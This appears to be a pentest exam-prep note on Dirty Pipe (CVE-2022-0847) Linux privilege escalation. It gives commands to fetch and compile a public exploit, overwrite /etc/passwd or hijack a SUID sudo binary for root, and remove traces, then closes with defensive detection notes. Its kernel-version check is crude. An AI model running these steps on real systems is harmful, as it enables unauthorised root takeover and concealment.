# Dirty Pipe (CVE-2022-0847) — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The target system is running a vulnerable Linux kernel version (5.8 to 5.16.11, 5.15.25, or 5.10.102) and has a C compiler (`gcc`) available.
>
> **FLOW:** ENUMERATE KERNEL → VERIFY COMPILER → DOWNLOAD/COMPILE EXPLOIT → OVERWRITE TARGET FILE → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `uname -r` → `which gcc` → `find / -perm -4000`
>
> **GOAL:** Exploit a flaw in the Linux kernel's pipe buffer initialization to overwrite arbitrary read-only, root-owned files (e.g., `/etc/passwd` or SUID binaries) and gain immediate `root` access.

---

## 🎯 OBJECTIVE

Leverage the Dirty Pipe vulnerability (CVE-2022-0847) to achieve local privilege escalation. By exploiting a logic error in how the kernel handles unidirectional pipe buffers, an unprivileged user can inject data into the page cache of any read-only file. This allows for the modification of critical system files, such as adding a backdoor user to `/etc/passwd` or hijacking a SUID binary, bypassing traditional file permission checks.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# One-liner vulnerability check
uname -r | grep -qE "^5\.(8|9|10|11|12|13|14|15|16)\." && echo "[!] VULNERABLE to Dirty Pipe" || echo "[-] Not vulnerable"

# Check for compiler availability
which gcc g++ make
```

## Manual

### Kernel Version Analysis

```bash
# Get exact kernel version
uname -r
uname -a

# Check OS distribution (for context on patch backports)
cat /etc/os-release
cat /etc/lsb-release
```

> [!CHECK]  
> **Vulnerable Kernel Ranges:**
> - Linux 5.8 and later
> - Fixed in: 5.16.11, 5.15.25, and 5.10.102
> - *Note:* Some distributions (like Ubuntu or RHEL) may backport the patch without changing the base kernel version string. If the kernel is in range but the exploit fails, it may already be patched.
> 
> **Prerequisites:**
> - `gcc` or `make` installed on the target to compile the Proof of Concept (PoC).
> - Ability to write to `/tmp` or another writable directory to stage the exploit.

---

# 🧭 02 — DECISION TREE

```text
                     KERNEL VERSION IDENTIFIED
                          │
                          ▼
                 Is kernel between 5.8 and 5.16.x?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Is gcc/make      Move to other 
              available?       vectors (SUID, 
                    │          Cron, Sudo, etc.)
                   YES
                    │
                    ▼
              Choose Exploitation Method:
              ├── Method 1: Overwrite /etc/passwd
              └── Method 2: Hijack SUID Binary
                    │
                    ▼
              Download, Compile, 
              and Execute Exploit
                    │
                    ▼
                  ROOT 
           (or File Corruption 🪦)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — `/etc/passwd` Modification

> [!WHEN]  
> You want a straightforward path to a root shell by injecting a new user with UID 0 or removing the root password hash.

### CHECK

```bash
# Verify kernel and compiler
uname -r
which gcc
```

### EXPLOIT

```bash
# 1. Download a reliable Dirty Pipe exploit (e.g., AlexisAhmed's collection)
git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits.git
cd CVE-2022-0847-DirtyPipe-Exploits

# 2. Compile the exploits
bash compile.sh
# This generates 'exploit-1' and 'exploit-2'

# 3. Execute exploit-1 (targets /etc/passwd)
./exploit-1

# Output example:
# Backing up /etc/passwd to /tmp/passwd.bak ...
# Setting root password to "piped"...
# Password: [enter "piped"]
# Restoring /etc/passwd from /tmp/passwd.bak...
# Done! Popping shell...
```

### VERIFY

```bash
id
whoami
# Expected: uid=0(root) gid=0(root) groups=0(root)
```

---

## Attack Vector 2 — SUID Binary Hijacking

> [!WHEN]  
> You prefer to hijack an existing SUID binary (like `/usr/bin/sudo` or `/usr/bin/su`) to spawn a root shell, or `/etc/passwd` modification is monitored/blocked.

### CHECK

```bash
# Identify a reliable SUID binary to hijack
find / -perm -4000 -type f 2>/dev/null | grep -E "(sudo|su|passwd)"
# Example target: /usr/bin/sudo
```

### EXPLOIT

```bash
# 1. Navigate to the compiled exploit directory
cd CVE-2022-0847-DirtyPipe-Exploits

# 2. Execute exploit-2, passing the path to the target SUID binary
./exploit-2 /usr/bin/sudo

# Output example:
# [+] hijacking suid binary..
# [+] dropping suid shell..
# [+] restoring suid binary..
# [+] popping root shell.. (dont forget to clean up /tmp/sh ;))
```

### VERIFY

```bash
id
whoami
# Expected: uid=0(root) gid=0(root) groups=0(root)
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
cat /root/root.txt  # If applicable
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0). If the system becomes unresponsive, the kernel may have panicked due to file corruption.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Dirty Pipe exploits can leave artifacts or temporarily corrupt files. Thorough cleanup is essential to restore system stability and maintain operational security.

### Remove Exploit Artifacts

```bash
# Remove the exploit directory and compiled binaries
rm -rf /tmp/CVE-2022-0847-DirtyPipe-Exploits
rm -f /tmp/exploit-1 /tmp/exploit-2

# If exploit-2 was used, remove the temporary shell it created
rm -f /tmp/sh
```

### Verify System State

```bash
# If exploit-1 was used, verify /etc/passwd was restored correctly
head -n 5 /etc/passwd

# Check for any lingering backdoor users
grep ":0:" /etc/passwd
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DIRTY PIPE (CVE-2022-0847)
│
├── Kernel version 5.8 – 5.16.x?
│      └── YES → Is gcc available?
│
├── Compiler available?
│      └── YES → Download Dirty Pipe PoC
│
├── Choose Method:
│      ├── /etc/passwd overwrite (exploit-1) → su root (pass: piped)
│      └── SUID binary hijack (exploit-2 /usr/bin/sudo) → Root shell
│
├── Exploit executed successfully?
│      └── YES → Verify root access
│
└── Cleanup required?
       └── YES → Delete /tmp/sh, remove exploit binaries, verify /etc/passwd
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check kernel version|`uname -r`|
|Quick vulnerability check|`uname -r \| grep -qE "^5\.(8\|9\|10\|11\|12\|13\|14\|15\|16)\." && echo "VULNERABLE"`|
|Check for compiler|`which gcc`|
|Download exploit|`git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits.git`|
|Compile exploits|`cd CVE-2022-0847-DirtyPipe-Exploits && bash compile.sh`|
|Exploit `/etc/passwd`|`./exploit-1` (Password: `piped`)|
|Exploit SUID binary|`./exploit-2 /usr/bin/sudo`|
|Verify root access|`id` / `whoami`|
|Clean up SUID artifact|`rm -f /tmp/sh`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Dirty Pipe Execution|Kernel logs (`dmesg`) showing unexpected pipe buffer anomalies or page cache modifications|Update kernel to >= 5.16.11, 5.15.25, or 5.10.102 immediately|
|Exploit Compilation|Process monitoring showing `gcc` execution by non-root users in `/tmp`|Restrict compiler access on production; mount `/tmp` as `noexec`|
|`/etc/passwd` Tampering|File Integrity Monitoring (FIM) alerts on `/etc/passwd` or `/etc/shadow`|Deploy robust FIM solutions; restrict write access to `/etc`|
|SUID Binary Modification|FIM alerts on changes to `/usr/bin/sudo`, `/usr/bin/su`, etc.|Monitor SUID binaries for unauthorized inode or content changes|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the kernel is running."**
> 
> The vulnerability is **a specific flaw in the Linux kernel's pipe buffer initialization that allows unprivileged users to overwrite data in the page cache of read-only files, completely bypassing filesystem permission checks.**

> [!TLDR]  
> **1. Check `uname -r` → 2. Verify `gcc` is present → 3. Download & compile Dirty Pipe PoC → 4. Execute exploit-1 (passwd) or exploit-2 (SUID) → 5. Verify root → 6. Clean up `/tmp/sh` and exploit binaries.**

> [!WARNING]  
> **Dirty Pipe carries a high risk of file corruption.** If the exploit targets the wrong file offset or is interrupted, it can permanently corrupt critical system files (like `/etc/passwd` or the kernel itself), potentially bricking the system. Always have a backup or recovery plan before executing kernel-level exploits in production environments.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

